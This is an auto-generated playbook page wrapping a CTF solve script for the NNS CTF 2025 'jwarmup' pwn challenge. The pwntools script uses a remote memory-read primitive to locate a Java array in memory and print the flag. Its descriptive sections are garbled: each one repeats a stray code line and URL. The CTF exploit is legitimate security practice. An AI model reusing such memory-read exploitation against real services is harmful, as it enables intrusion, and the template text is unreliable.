# writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A17DBFBB1A4F6E40`
> Repository: norske-nokkelsnikere/nns-ctf-2025
> Original path: challenges/pwn/jwarmup/writeup/solve.py
> Source: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/challenges/pwn/jwarmup/writeup/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Nns CTF 2025
**Difficulty:** 

## Description

io = remote("localhost", 1337) https://github.com/openjdk/jdk/blob/890adb6410dab4606a4f26a942aed02fb2f55387/src/hotspot/share/oops/arrayOop.hpp#L35-L39

## Concept

io = remote("localhost", 1337) https://github.com/openjdk/jdk/blob/890adb6410dab4606a4f26a942aed02fb2f55387/src/hotspot/share/oops/arrayOop.hpp#L35-L39

## Objective

Use the documented writeup script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- writeup
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

io = remote("localhost", 1337) https://github.com/openjdk/jdk/blob/890adb6410dab4606a4f26a942aed02fb2f55387/src/hotspot/share/oops/arrayOop.hpp#L35-L39

**Expected:** The script's inputs and assumptions match the target.

### exploitation: writeup

Run the documented writeup script with challenge-specific values.

```python
from pwn import *

context.log_level = "DEBUG"

io = remote("1877b972-6260-475f-97ec-1b3a55146fa9.chall.dev.nnsc.tf", 41337, ssl=True)
# io = remote("localhost", 1337)

def readmem(p):
    io.sendline(hex(p)[2:].encode())
    return int(io.recvline().decode().split(" ")[-1], 16)

def read32(p):
    return (
        (readmem(p + 3) << 24)
        | (readmem(p + 2) << 16)
        | (readmem(p + 1) << 8)
        | readmem(p)
    )

addr = int(io.recvline().decode().split(" ")[-1], 16) << 3
buf_addr = read32(addr + 20) << 3
buf_size = read32(buf_addr + 12)

print("buf addr", hex(buf_addr))
print("buf size", hex(buf_size))
# https://github.com/openjdk/jdk/blob/890adb6410dab4606a4f26a942aed02fb2f55387/src/hotspot/share/oops/arrayOop.hpp#L35-L39
flag = "".join(chr(readmem(buf_addr + 16 + i)) for i in range(buf_size))
print(flag)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `norske-nokkelsnikere/nns-ctf-2025`
- Path: `challenges/pwn/jwarmup/writeup/solve.py`
- Commit: `809215777309f17e658dcace45992410ed3f9883`
- URL: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/challenges/pwn/jwarmup/writeup/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
